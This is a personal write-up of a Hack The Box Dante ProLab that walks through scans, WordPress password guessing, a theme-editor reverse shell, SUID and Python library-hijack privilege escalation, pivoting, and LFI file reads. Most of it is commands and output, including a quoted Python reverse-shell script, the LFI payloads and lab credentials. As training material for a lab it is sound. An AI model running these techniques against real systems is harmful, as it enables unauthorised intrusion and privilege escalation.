---
title: "Hack The Box - Dante ProLab"
date: 2026-07-10 23:21:00 +0530
categories:
  - HackTheBox
  - ProLabs
tags:
  - ProLabs
  - active-directory
  - pivoting
  - network-pentesting
---
# Entry Point
Starting off my First Pro Labs so we are given entry point with `10.10.110.0/24`

# I'm nuts and bolts about you - 10.10.110.100
now giving it a scan with `rustscan` we find 1 host up `10.10.110.100`
scanning it with nmap gives the following result

```
❯ sudo nmap -A -p- -sS -T4 10.10.110.100
[sudo] password for nicetrykiddo: 
Starting Nmap 7.99 ( https://nmap.org ) at 2026-04-14 16:23 +0530
Stats: 0:00:04 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 0.08% done
Stats: 0:01:50 elapsed; 0 hosts completed (1 up), 1 undergoing SYN Stealth Scan
SYN Stealth Scan Timing: About 46.46% done; ETC: 16:27 (0:02:07 remaining)
Nmap scan report for 10.10.110.100
Host is up (0.21s latency).
Not shown: 65532 filtered tcp ports (no-response)
PORT      STATE SERVICE VERSION
21/tcp    open  ftp     vsftpd 3.0.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_Can't get directory listing: PASV IP 172.16.1.100 is not the same as 10.10.110.100
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:10.10.14.115
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 3
|      vsFTPd 3.0.3 - secure, fast, stable
|_End of status
22/tcp    open  ssh     OpenSSH 8.2p1 Ubuntu 4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 8f:a2:ff:cf:4e:3e:aa:2b:c2:6f:f4:5a:2a:d9:e9:da (RSA)
|   256 07:83:8e:b6:f7:e6:72:e9:65:db:42:fd:ed:d6:93:ee (ECDSA)
|_  256 13:45:c5:ca:db:a6:b4:ae:9c:09:7d:21:cd:9d:74:f4 (ED25519)
65000/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
| http-robots.txt: 2 disallowed entries 
|_/wordpress DANTE{Y0u_Cant_G3t_at_m3_br0!}
|_http-server-header: Apache/2.4.41 (Ubuntu)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router|firewall
Running (JUST GUESSING): Linux 4.X|5.X|6.X (97%), MikroTik RouterOS 7.X (91%), IPFire 2.X (88%)
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3 cpe:/o:ipfire:ipfire:2.27 cpe:/o:linux:linux_kernel:6.1
Aggressive OS guesses: Linux 4.19 - 5.15 (97%), Linux 4.15 - 5.19 (91%), Linux 5.0 - 5.14 (91%), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3) (91%), Linux 4.15 (90%), IPFire 2.27 (Linux 5.15 - 6.1) (88%), Linux 6.12 (88%), Linux 5.4 (87%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 21/tcp)
HOP RTT       ADDRESS
1   ...
2   209.74 ms 10.10.110.100

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 221.62 seconds
```

3 ports open and our first flag

`DANTE{Y0u_Cant_G3t_at_m3_br0!}`

# It's easier this way - 10.10.110.100
since we know the web app is running on [http://10.10.110.100:65000](http://10.10.110.100:65000/wordpress/) we would first like to scan the ftp server since we can analyse it faster

`set ftp:passive-mode no` for `lftp`

seems like root folder is `Transfer` with 2 sub folders `Incoming` and `Outgoing` where `Outgoing` is empty and `Incoming` has a `todo.txt` with some notes in it

```
lftp 10.10.110.100:/Transfer/Incoming> cat todo.txt
- Finalize Wordpress permission changes - PENDING      
- Update links to to utilize DNS Name prior to changing to port 80 - PENDING
- Remove LFI vuln from the other site - PENDING
- Reset James' password to something more secure - PENDING
- Harden the system prior to the Junior Pen Tester assessment - IN PROGRESS
```

nothing much in ftp
now checking `http://10.10.110.100:65000/wordpress/wp-admin/` we find ourself at wp login page lets give it a check with `wpscan`

```
❯ wpscan --url http://10.10.110.100:65000/wordpress/ -e vp
_______________________________________________________________
         __          _______   _____
         \ \        / /  __ \ / ____|
          \ \  /\  / /| |__) | (___   ___  __ _ _ __ ®
           \ \/  \/ / |  ___/ \___ \ / __|/ _` | '_ \
            \  /\  /  | |     ____) | (__| (_| | | | |
             \/  \/   |_|    |_____/ \___|\__,_|_| |_|

         WordPress Security Scanner by the WPScan Team
                         Version 3.8.28
                               
       @_WPScan_, @ethicalhack3r, @erwan_lr, @firefart
_______________________________________________________________

[i] Updating the Database ...
[i] Update completed.

[+] URL: http://10.10.110.100:65000/wordpress/ [10.10.110.100]
[+] Started: Tue Apr 14 17:00:32 2026

Interesting Finding(s):

[+] Headers
 | Interesting Entry: Server: Apache/2.4.41 (Ubuntu)
 | Found By: Headers (Passive Detection)
 | Confidence: 100%

[+] robots.txt found: http://10.10.110.100:65000/wordpress/robots.txt
 | Found By: Robots Txt (Aggressive Detection)
 | Confidence: 100%

[+] XML-RPC seems to be enabled: http://10.10.110.100:65000/wordpress/xmlrpc.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | References:
 |  - http://codex.wordpress.org/XML-RPC_Pingback_API
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_ghost_scanner/
 |  - https://www.rapid7.com/db/modules/auxiliary/dos/http/wordpress_xmlrpc_dos/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_xmlrpc_login/
 |  - https://www.rapid7.com/db/modules/auxiliary/scanner/http/wordpress_pingback_access/

[+] WordPress readme found: http://10.10.110.100:65000/wordpress/readme.html
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] Debug Log found: http://10.10.110.100:65000/wordpress/wp-content/debug.log
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%
 | Reference: https://codex.wordpress.org/Debugging_in_WordPress

[+] Upload directory has listing enabled: http://10.10.110.100:65000/wordpress/wp-content/uploads/
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 100%

[+] The external WP-Cron seems to be enabled: http://10.10.110.100:65000/wordpress/wp-cron.php
 | Found By: Direct Access (Aggressive Detection)
 | Confidence: 60%
 | References:
 |  - https://www.iplocation.net/defend-wordpress-from-ddos
 |  - https://github.com/wpscanteam/wpscan/issues/1299

[+] WordPress version 5.4.1 identified (Insecure, released on 2020-04-29).
 | Found By: Rss Generator (Passive Detection)
 |  - http://10.10.110.100:65000/wordpress/index.php/feed/, <generator>https://wordpress.org/?v=5.4.1</generator>
 |  - http://10.10.110.100:65000/wordpress/index.php/comments/feed/, <generator>https://wordpress.org/?v=5.4.1</generator>

[+] WordPress theme in use: twentytwenty
 | Location: http://10.10.110.100:65000/wordpress/wp-content/themes/twentytwenty/
 | Last Updated: 2025-12-03T00:00:00.000Z
 | Readme: http://10.10.110.100:65000/wordpress/wp-content/themes/twentytwenty/readme.txt
 | [!] The version is out of date, the latest version is 3.0
 | Style URL: http://10.10.110.100:65000/wordpress/wp-content/themes/twentytwenty/style.css?ver=1.2
 | Style Name: Twenty Twenty
 | Style URI: https://wordpress.org/themes/twentytwenty/
 | Description: Our default theme for 2020 is designed to take full advantage of the flexibility of the block editor...
 | Author: the WordPress team
 | Author URI: https://wordpress.org/
 |
 | Found By: Css Style In Homepage (Passive Detection)
 |
 | Version: 1.2 (80% confidence)
 | Found By: Style (Passive Detection)
 |  - http://10.10.110.100:65000/wordpress/wp-content/themes/twentytwenty/style.css?ver=1.2, Match: 'Version: 1.2'

[+] Enumerating Vulnerable Plugins (via Passive Methods)

[i] No plugins Found.

[!] No WPScan API Token given, as a result vulnerability data has not been output.
[!] You can get a free API token with 25 daily requests by registering at https://wpscan.com/register

[+] Finished: Tue Apr 14 17:00:44 2026
[+] Requests Done: 49
[+] Cached Requests: 6
[+] Data Sent: 11.805 KB
[+] Data Received: 23.434 MB
[+] Memory used: 327.938 MB
[+] Elapsed time: 00:00:11
```

okay so now we know the exact version of the wordpress
`[+] WordPress version 5.4.1 identified (Insecure, released on 2020-04-29).`

now we need login credentials, now trying to make a custom wordlist for the login page via cewl, since we already know the user could be admin / james(from todo.txt)

```zsh
❯ cewl http://10.10.110.100:65000/wordpress/index.php/about/ > wordlist.txt
❯ wc wordlist.txt
 494  501 3725 wordlist.txt
```

494 lines, running against two username in burp intruder

![[wploginburpintruder.png]]

success on `james:Toyota`
now we can go to appearance -> theme editor -> change the index.php or 404.php to a reverse shell code from `https://www.revshells.com/`, I personally use PHP PentestMonkey in this case after changing my ip and port after setting up the listener.
make sure to change the active theme theme , in this case i selected twenty nineteen, and also select the correct theme in the editor.

now we have a connection back
```zsh
❯ nc -lvnp 9001
Listening on 0.0.0.0 9001
Connection received on 10.10.110.100 52604
Linux DANTE-WEB-NIX01 5.4.0-29-generic #33-Ubuntu SMP Wed Apr 29 14:32:27 UTC 2020 x86_64 x86_64 x86_64 GNU/Linux
 05:50:22 up  9:20,  2 users,  load average: 0.00, 0.00, 0.01
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
james    :0       :0               20:31   ?xdm?   5:41   0.01s /usr/lib/gdm3/gdm-x-session --run-script env GNOME_SHELL_SESSION_MODE=ubuntu /usr/bin/gnome-session --systemd --session=ubuntu
root     pts/5    10.10.14.114     04:30    1:19m  0.01s  0.01s -bash
uid=33(www-data) gid=33(www-data) groups=33(www-data)
sh: 0: can't access tty; job control turned off
$ 
```

before doing anything i like to configure the terminal the following way

```zsh
$ python3 -c "import pty; pty.spawn('/bin/bash')"
www-data@DANTE-WEB-NIX01:/$ export TERM=xterm
export TERM=xterm
www-data@DANTE-WEB-NIX01:/$ stty rows 45 columns 180
stty rows 45 columns 180
```

now checking `/var/www/html/wordpress/` I found mysql db credentials like `wp-config.php` containing
```
/** MySQL database username */
define( 'DB_USER', 'shaun' );

/** MySQL database password */
define( 'DB_PASSWORD', 'password' );
```

now i tried to login as `james`

```zsh
www-data@DANTE-WEB-NIX01:/$ su - james
su - james
Password: Toyota                

james@DANTE-WEB-NIX01:~$ id
id
uid=1001(james) gid=1001(james) groups=1001(james)
```

now checking files

```zsh
james@DANTE-WEB-NIX01:~$ ls
ls
Desktop  Documents  Downloads  flag.txt  Music  Pictures  Public  Templates  Videos
james@DANTE-WEB-NIX01:~$ cat flag.txt
cat flag.txt
DANTE{j4m3s_NEEd5_a_p455w0rd_M4n4ger!}
james@DANTE-WEB-NIX01:~$ 
```

# Show me the way - 10.10.110.100

now next path was to get root on the machine therefore I started checking for SUID binaries as `sudo -l` didnt gave out much

```zsh
james@DANTE-WEB-NIX01:~$ sudo -l
sudo -l
[sudo] password for james: Toyota

Sorry, user james may not run sudo on localhost.
james@DANTE-WEB-NIX01:~$ find / -perm -4000 2>/dev/null
find / -perm -4000 2>/dev/null
/usr/bin/mount
/usr/bin/chsh
/usr/bin/pkexec
/usr/bin/su
/usr/bin/fusermount
/usr/bin/umount
/usr/bin/newgrp
/usr/bin/vmware-user-suid-wrapper
/usr/bin/chfn
/usr/bin/gpasswd
/usr/bin/passwd
/usr/bin/find
/usr/bin/sudo
```

filtering out junk binaries we find ourself with `/usr/bin/find` and we can use it to get a privileged shell

```zsh
$ find . -exec /bin/sh -p \; -quit
find . -exec /bin/sh -p \; -quit
# 
```

you can read more about it here `https://gtfobins.org/gtfobins/find/`
now we can read the root flag

```zsh
# cd /root
cd /root
# ls
ls
agent  chisel  flag.txt  linpeas.sh  snap  wordpress_backup  wordpress.tar.bz2
# cat flag.txt
cat flag.txt
DANTE{Too_much_Pr1v!!!!}
# 
```

# Seclusion is an illusion - 172.16.1.10
after checking a few files i found some more credentials

```zsh
bash-5.0# cat .bash_history
cat .bash_history
cd /home/balthazar
rm .mysql_history
mysql -u balthazar -p TheJoker12345!
bash-5.0# 
```

now since it was easier to scan the network for other machines
I used `DANTE-WEB-NIX01` to run a simple for loop to look for active hosts

```zsh
root@DANTE-WEB-NIX01:~# for ip in 172.16.1.{1..254}; do ping -n -c 1 "$ip" >/dev/null 2>&1 && echo "$ip"; done
172.16.1.5
172.16.1.10
172.16.1.12
172.16.1.13
172.16.1.17
172.16.1.19
172.16.1.20
172.16.1.100
172.16.1.101
172.16.1.102
```

- can also use `for ip in 172.16.1.{1..254}; do ping -c1 -W1 "$ip" >/dev/null 2>&1 & done; wait; awk 'NR>1 && $3=="0x2" {print $1}' /proc/net/arp` as its faster

10 hosts... now i setup dynamic chaining using'
`ssh -D 1080 -i id_rsa root@10.10.110.100`
and check open ports of first two hosts

```zsh
❯ sudo proxychains -q nmap -sT -Pn -T4 172.16.1.5
Starting Nmap 7.99 ( https://nmap.org ) at 2026-04-16 22:47 +0530
Nmap scan report for 172.16.1.5
Host is up (0.00s latency).
Not shown: 992 closed tcp ports (conn-refused)
PORT     STATE SERVICE
21/tcp   open  ftp
111/tcp  open  rpcbind
135/tcp  open  msrpc
139/tcp  open  netbios-ssn
445/tcp  open  microsoft-ds
1433/tcp open  ms-sql-s
2049/tcp open  nfs
5985/tcp open  wsman

Nmap done: 1 IP address (1 host up) scanned in 400.10 seconds

❯ sudo proxychains -q nmap -sT -Pn -T4 172.16.1.10
Starting Nmap 7.99 ( https://nmap.org ) at 2026-04-16 22:48 +0530
Nmap scan report for 172.16.1.10
Host is up (0.00s latency).
Not shown: 996 closed tcp ports (conn-refused)
PORT    STATE SERVICE
22/tcp  open  ssh
80/tcp  open  http
139/tcp open  netbios-ssn
445/tcp open  microsoft-ds

Nmap done: 1 IP address (1 host up) scanned in 385.37 seconds
```

now since `172.16.1.10` had port 80 open i wanted to check it out once

```
❯ proxychains -q smbclient -L //172.16.1.10 --no-pass
Can't load /etc/samba/smb.conf - run testparm to debug it

	Sharename       Type      Comment
	---------       ----      -------
	print$          Disk      Printer Drivers
	SlackMigration  Disk      
	IPC$            IPC       IPC Service (DANTE-NIX02 server (Samba, Ubuntu))
SMB1 disabled -- no workgroup available
```

lets check whats inside them

```
❯ proxychains -q smbclient //172.16.1.10/SlackMigration --no-pass
Can't load /etc/samba/smb.conf - run testparm to debug it
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Mon Apr 12 20:09:41 2021
  ..                                  D        0  Fri Aug 26 02:13:55 2022
  admintasks.txt                      N      279  Mon May 18 20:54:22 2020

		13758504 blocks of size 1024. 1578144 blocks available
smb: \> get admintasks.txt
getting file \admintasks.txt of size 279 as admintasks.txt (0.3 KiloBytes/sec) (average 0.3 KiloBytes/sec)
smb: \> quit
❯ cat admintasks.txt
-Remove wordpress install from web root - PENDING
-Reinstate Slack integration on Ubuntu machine - PENDING
-Remove old employee accounts - COMPLETE
-Inform Margaret of the new changes - COMPLETE
-Remove account restrictions on Margarets account post-promotion to admin - PENDING
```

seems like we have a user named `Margaret` 
since there is an open port on 172.16.1.10 - port 80
I then checked it

![[dante_hosting.png]]

checking out other directories by clicking buttons like about leads us to
`http://172.16.1.10/nav.php?page=about.html`
which is quite interesting then i thought to to check for LFI

`http://172.16.1.10/nav.php?page=/etc/hosts`
response -
`127.0.0.1 localhost DANTE-NIX02 127.0.1.1 ubuntu # The following lines are desirable for IPv6 capable hosts ::1 ip6-localhost ip6-loopback fe00::0 ip6-localnet ff00::0 ip6-mcastprefix ff02::1 ip6-allnodes ff02::2 ip6-allrouters`
which confirms a solid LFI
now checking `http://172.16.1.10/nav.php?=/var/www/html/wpconfig.php`
we get a 500 Internal error instead of a response code of 200 with a white page.
now i tried php filters to get the content of `wp-config.php`
`http://172.16.1.10/nav.php?page=php://filter/convert.base64-encode/resource=/var/www/html/wp-config.php`
this gives a response code of 200 with a white page, which indicates there doesnt exist any file like `/var/www/html/wp-config.php`
which indicates we need to look for wordpress installations in this machine, I then checked
for paths using ffuf and some manual guesses with context of the previous machine 

`http://172.16.1.10/nav.php?page=php://filter/convert.base64-encode/resource=/var/www/html/wordpress/wp-config.php`

gives a response with the following content -

```
PD9waHANCi8qKg0KICogVGhlIGJhc2UgY29uZmlndXJhdGlvbiBmb3IgV29yZFByZXNzDQogKg0KICogVGhlIHdwLWNvbmZpZy5waHAgY3JlYXRpb24gc2NyaXB0IHVzZXMgdGhpcyBmaWxlIGR1cmluZyB0aGUNCiAqIGluc3RhbGxhdGlvbi4gWW91IGRvbid0IGhhdmUgdG8gdXNlIHRoZSB3ZWIgc2l0ZSwgeW91IGNhbg0KICogY29weSB0aGlzIGZpbGUgdG8gIndwLWNvbmZpZy5waHAiIGFuZCBmaWxsIGluIHRoZSB2YWx1ZXMuDQogKg0KICogVGhpcyBmaWxlIGNvbnRhaW5zIHRoZSBmb2xsb3dpbmcgY29uZmlndXJhdGlvbnM6DQogKg0KICogKiBNeVNRTCBzZXR0aW5ncw0KICogKiBTZWNyZXQga2V5cw0KICogKiBEYXRhYmFzZSB0YWJsZSBwcmVmaXgNCiAqICogQUJTUEFUSA0KICoNCiAqIEBsaW5rIGh0dHBzOi8vd29yZHByZXNzLm9yZy9zdXBwb3J0L2FydGljbGUvZWRpdGluZy13cC1jb25maWctcGhwLw0KICoNCiAqIEBwYWNrYWdlIFdvcmRQcmVzcw0KICovDQoNCi8vICoqIE15U1FMIHNldHRpbmdzIC0gWW91IGNhbiBnZXQgdGhpcyBpbmZvIGZyb20geW91ciB3ZWIgaG9zdCAqKiAvLw0KLyoqIFRoZSBuYW1lIG9mIHRoZSBkYXRhYmFzZSBmb3IgV29yZFByZXNzICovDQpkZWZpbmUoICdEQl9OQU1FJyAnd29yZHByZXNzJyApOw0KDQovKiogTXlTUUwgZGF0YWJhc2UgdXNlcm5hbWUgKi8NCmRlZmluZSggJ0RCX1VTRVInLCAnbWFyZ2FyZXQnICk7DQoNCi8qKiBNeVNRTCBkYXRhYmFzZSBwYXNzd29yZCAqLw0KZGVmaW5lKCAnREJfUEFTU1dPUkQnLCAnV2VsY29tZTEhMkAzIycgKTsNCg0KLyoqIE15U1FMIGhvc3RuYW1lICovDQpkZWZpbmUoICdEQl9IT1NUJywgJ2xvY2FsaG9zdCcgKTsNCg0KLyoqIERhdGFiYXNlIENoYXJzZXQgdG8gdXNlIGluIGNyZWF0aW5nIGRhdGFiYXNlIHRhYmxlcy4gKi8NCmRlZmluZSggJ0RCX0NIQVJTRVQnLCAndXRmOCcgKTsNCg0KLyoqIFRoZSBEYXRhYmFzZSBDb2xsYXRlIHR5cGUuIERvbid0IGNoYW5nZSB0aGlzIGlmIGluIGRvdWJ0LiAqLw0KZGVmaW5lKCAnREJfQ09MTEFURScsICcnICk7DQoNCi8qKiNAKw0KICogQXV0aGVudGljYXRpb24gVW5pcXVlIEtleXMgYW5kIFNhbHRzLg0KICoNCiAqIENoYW5nZSB0aGVzZSB0byBkaWZmZXJlbnQgdW5pcXVlIHBocmFzZXMhDQogKiBZb3UgY2FuIGdlbmVyYXRlIHRoZXNlIHVzaW5nIHRoZSB7QGxpbmsgaHR0cHM6Ly9hcGkud29yZHByZXNzLm9yZy9zZWNyZXQta2V5LzEuMS9zYWx0LyBXb3JkUHJlc3Mub3JnIHNlY3JldC1rZXkgc2VydmljZX0NCiAqIFlvdSBjYW4gY2hhbmdlIHRoZXNlIGF0IGFueSBwb2ludCBpbiB0aW1lIHRvIGludmFsaWRhdGUgYWxsIGV4aXN0aW5nIGNvb2tpZXMuIFRoaXMgd2lsbCBmb3JjZSBhbGwgdXNlcnMgdG8gaGF2ZSB0byBsb2cgaW4gYWdhaW4uDQogKg0KICogQHNpbmNlIDIuNi4wDQogKi8NCmRlZmluZSggJ0FVVEhfS0VZJywgICAgICAgICAncHV0IHlvdXIgdW5pcXVlIHBocmFzZSBoZXJlJyApOw0KZGVmaW5lKCAnU0VDVVJFX0FVVEhfS0VZJywgICdwdXQgeW91ciB1bmlxdWUgcGhyYXNlIGhlcmUnICk7DQpkZWZpbmUoICdMT0dHRURfSU5fS0VZJywgICAgJ3B1dCB5b3VyIHVuaXF1ZSBwaHJhc2UgaGVyZScgKTsNCmRlZmluZSggJ05PTkNFX0tFWScsICAgICAgICAncHV0IHlvdXIgdW5pcXVlIHBocmFzZSBoZXJlJyApOw0KZGVmaW5lKCAnQVVUSF9TQUxUJywgICAgICAgICdwdXQgeW91ciB1bmlxdWUgcGhyYXNlIGhlcmUnICk7DQpkZWZpbmUoICdTRUNVUkVfQVVUSF9TQUxUJywgJ3B1dCB5b3VyIHVuaXF1ZSBwaHJhc2UgaGVyZScgKTsNCmRlZmluZSggJ0xPR0dFRF9JTl9TQUxUJywgICAncHV0IHlvdXIgdW5pcXVlIHBocmFzZSBoZXJlJyApOw0KZGVmaW5lKCAnTk9OQ0VfU0FMVCcsICAgICAgICdwdXQgeW91ciB1bmlxdWUgcGhyYXNlIGhlcmUnICk7DQoNCi8qKiNALSovDQoNCi8qKg0KICogV29yZFByZXNzIERhdGFiYXNlIFRhYmxlIHByZWZpeC4NCiAqDQogKiBZb3UgY2FuIGhhdmUgbXVsdGlwbGUgaW5zdGFsbGF0aW9ucyBpbiBvbmUgZGF0YWJhc2UgaWYgeW91IGdpdmUgZWFjaA0KICogYSB1bmlxdWUgcHJlZml4LiBPbmx5IG51bWJlcnMsIGxldHRlcnMsIGFuZCB1bmRlcnNjb3JlcyBwbGVhc2UhDQogKi8NCiR0YWJsZV9wcmVmaXggPSAnd3BfJzsNCg0KLyoqDQogKiBGb3IgZGV2ZWxvcGVyczogV29yZFByZXNzIGRlYnVnZ2luZyBtb2RlLg0KICoNCiAqIENoYW5nZSB0aGlzIHRvIHRydWUgdG8gZW5hYmxlIHRoZSBkaXNwbGF5IG9mIG5vdGljZXMgZHVyaW5nIGRldmVsb3BtZW50Lg0KICogSXQgaXMgc3Ryb25nbHkgcmVjb21tZW5kZWQgdGhhdCBwbHVnaW4gYW5kIHRoZW1lIGRldmVsb3BlcnMgdXNlIFdQX0RFQlVHDQogKiBpbiB0aGVpciBkZXZlbG9wbWVudCBlbnZpcm9ubWVudHMuDQogKg0KICogRm9yIGluZm9ybWF0aW9uIG9uIG90aGVyIGNvbnN0YW50cyB0aGF0IGNhbiBiZSB1c2VkIGZvciBkZWJ1Z2dpbmcsDQogKiB2aXNpdCB0aGUgZG9jdW1lbnRhdGlvbi4NCiAqDQogKiBAbGluayBodHRwczovL3dvcmRwcmVzcy5vcmcvc3VwcG9ydC9hcnRpY2xlL2RlYnVnZ2luZy1pbi13b3JkcHJlc3MvDQogKi8NCmRlZmluZSggJ1dQX0RFQlVHJywgZmFsc2UgKTsNCg0KLyogVGhhdCdzIGFsbCwgc3RvcCBlZGl0aW5nISBIYXBweSBwdWJsaXNoaW5nLiAqLw0KDQovKiogQWJzb2x1dGUgcGF0aCB0byB0aGUgV29yZFByZXNzIGRpcmVjdG9yeS4gKi8NCmlmICggISBkZWZpbmVkKCAnQUJTUEFUSCcgKSApIHsNCglkZWZpbmUoICdBQlNQQVRIJywgX19ESVJfXyAuICcvJyApOw0KfQ0KDQovKiogU2V0cyB1cCBXb3JkUHJlc3MgdmFycyBhbmQgaW5jbHVkZWQgZmlsZXMuICovDQpyZXF1aXJlX29uY2UgQUJTUEFUSCAuICd3cC1zZXR0aW5ncy5waHAnOw0K
```

decoding it gives the following php code

```php
<?php
/**
 * The base configuration for WordPress
 *
 * The wp-config.php creation script uses this file during the
 * installation. You don't have to use the web site, you can
 * copy this file to "wp-config.php" and fill in the values.
 *
 * This file contains the following configurations:
 *
 * * MySQL settings
 * * Secret keys
 * * Database table prefix
 * * ABSPATH
 *
 * @link https://wordpress.org/support/article/editing-wp-config-php/
 *
 * @package WordPress
 */

// ** MySQL settings - You can get this info from your web host ** //
/** The name of the database for WordPress */
define( 'DB_NAME' 'wordpress' );

/** MySQL database username */
define( 'DB_USER', 'margaret' );

/** MySQL database password */
define( 'DB_PASSWORD', 'Welcome1!2@3#' );

/** MySQL hostname */
define( 'DB_HOST', 'localhost' );

/** Database Charset to use in creating database tables. */
define( 'DB_CHARSET', 'utf8' );

/** The Database Collate type. Don't change this if in doubt. */
define( 'DB_COLLATE', '' );

/**#@+
 * Authentication Unique Keys and Salts.
 *
 * Change these to different unique phrases!
 * You can generate these using the {@link https://api.wordpress.org/secret-key/1.1/salt/ WordPress.org secret-key service}
 * You can change these at any point in time to invalidate all existing cookies. This will force all users to have to log in again.
 *
 * @since 2.6.0
 */
define( 'AUTH_KEY',         'put your unique phrase here' );
define( 'SECURE_AUTH_KEY',  'put your unique phrase here' );
define( 'LOGGED_IN_KEY',    'put your unique phrase here' );
define( 'NONCE_KEY',        'put your unique phrase here' );
define( 'AUTH_SALT',        'put your unique phrase here' );
define( 'SECURE_AUTH_SALT', 'put your unique phrase here' );
define( 'LOGGED_IN_SALT',   'put your unique phrase here' );
define( 'NONCE_SALT',       'put your unique phrase here' );

/**#@-*/

/**
 * WordPress Database Table prefix.
 *
 * You can have multiple installations in one database if you give each
 * a unique prefix. Only numbers, letters, and underscores please!
 */
$table_prefix = 'wp_';

/**
 * For developers: WordPress debugging mode.
 *
 * Change this to true to enable the display of notices during development.
 * It is strongly recommended that plugin and theme developers use WP_DEBUG
 * in their development environments.
 *
 * For information on other constants that can be used for debugging,
 * visit the documentation.
 *
 * @link https://wordpress.org/support/article/debugging-in-wordpress/
 */
define( 'WP_DEBUG', false );

/* That's all, stop editing! Happy publishing. */

/** Absolute path to the WordPress directory. */
if ( ! defined( 'ABSPATH' ) ) {
	define( 'ABSPATH', __DIR__ . '/' );
}

/** Sets up WordPress vars and included files. */
require_once ABSPATH . 'wp-settings.php';
```

now trying ssh `proxychains ssh margaret@172.16.1.10`
with same password as db we are in the machine but with a limited shell
so `margaret:Welcome1!2@3#`

```zsh
margaret:~$ ?
cd  clear  exit  help  history  lpath  lsudo  vim
```

now we can get the flag with `vim flag.txt`

`DANTE{LF1_M@K3s_u5_lol}`

# Snake it 'til you make it - 172.16.1.10

now to get full interactive shell we can try to use vim shell trick by going into vim
then `:set shell=/bin/bash` and then type `:shell` to get the shell
now since other task points towards Slack
`-Reinstate Slack integration on Ubuntu machine - PENDING`
we find ourself Slack folder in `.config` i zipped it and transferred it to my own local machine.
every folder was kind of junk except the exported_data folder which contained users.json and the folder structure was something like this

```zsh
❯ tree
.
├── channels.json
├── integration_logs.json
├── project
│   └── 2020-05-18.json
├── secure
│   └── 2020-05-18.json
├── team
│   └── 2020-05-18.json
├── users.json
└── welcome
    └── 2020-05-18.json

5 directories, 7 files
```

there were two users `Margaret` and `Frank`
the interesting file was `2020-05-18.json`
Margaret revealed the password of Frank `TractorHeadtorchDeskmat` in the following message
`"text": "I also set you a new password on the Ubuntu box - TractorHeadtorchDeskmat, same username",`

Frank also reveals the password for ubuntu images in the following line
`Ahh sorry about that - its STARS5678FORTUNE401`

now I logged in frank account with the credentials `frank:TractorHeadtorchDeskmat` and saw two py files in the home dir

```zsh
frank@DANTE-NIX02:~$ ls
apache_restart.py  Documents  Music     Public       snap       url.py
Desktop            Downloads  Pictures  __pycache__  Templates  Videos
```

thats `url.py`

```python
import os
import pty
import socket

lhost = "172.16.1.100"
lport = 4444

ZIP_DEFLATED = 0

class ZipFile:
    def close(*args):
        return

    def write(*args):
        return

    def __init__(self, *args):
        return

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((lhost, lport))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
os.putenv("HISTFILE",'/dev/null')
pty.spawn("/bin/bash")
s.close()
```

and this is `apache_restart.py`

```python
import call
import urllib
url = urllib.urlopen(localhost)
page= url.getcode()
if page ==200:
	print ("We're all good!")
else:
	print("We're failing!")
	call(["systemctl start apache2"], shell=True)
```

very interesting!
instead of importing call from `subprocess` its doing a direct import of `call`
now I had a very interesting path in my mind and immediately checked the running process and also using `pspy64` from `https://github.com/dominicbreuker/pspy` which I transferred to `DANTE-NIX02`

```zsh
frank@DANTE-NIX02:~$ ps aux | grep apache*
root        3790  0.0  0.0   2616   528 ?        Ss   12:07   0:00 /bin/sh -c python3 /home/frank/apache_restart.py; sleep 1; rm /home/frank/call.py; sleep 1; rm /home/frank/urllib.py
root        3791  0.0  0.4  29160 16320 ?        S    12:07   0:00 python3 /home/frank/apache_restart.py
frank      12297  0.0  0.0   9052   720 pts/7    R+   13:31   0:00 grep --color=auto apache_restart.py
```

`pspy64` shows `apache_restart.py` was being executed repeatedly!
the problem with the python code is that it imports call the wrong way
`import call`
and uses call function, which could be easily hijacked if I tried to make a `call.py` in the same working directory and since `apache_restart.py` was being executed as root, `call.py` would be executed as root
and since this was done as `apache_restart.py` only had read permissions and the owner of the file was `root` then I made a simple python script for `call.py` which makes a suid binary for me which I can easily use for priv esc

```python
import subprocess, os
subprocess.run(["cp", "/bin/bash", "/home/frank/output"], check=True)
subprocess.run(["chmod", "4755", "/home/frank/output"], check=True)
```

checking the directory after a moment we find

```zsh
frank@DANTE-NIX02:~$ ls
apache_restart.py  Desktop  Documents  Downloads  Music  output  output.c  Pictures  Public  __pycache__  snap  Templates  url.py  Videos
```

since `apache_restart.py` is executed every 1 minute...
now we can just execute the output binary and get the flag

```zsh
frank@DANTE-NIX02:~$ ./output -p
output-5.0# id && whoami
uid=1000(frank) gid=1000(frank) euid=0(root) groups=1000(frank)
root
output-5.0# cd /root && ls
Desktop  Documents  Downloads  flag.txt  lshell  Music	omsagent-1.14.19-0.universal.x64.sh  Pictures  Public  snap  Templates	Videos
output-5.0# cat flag.txt
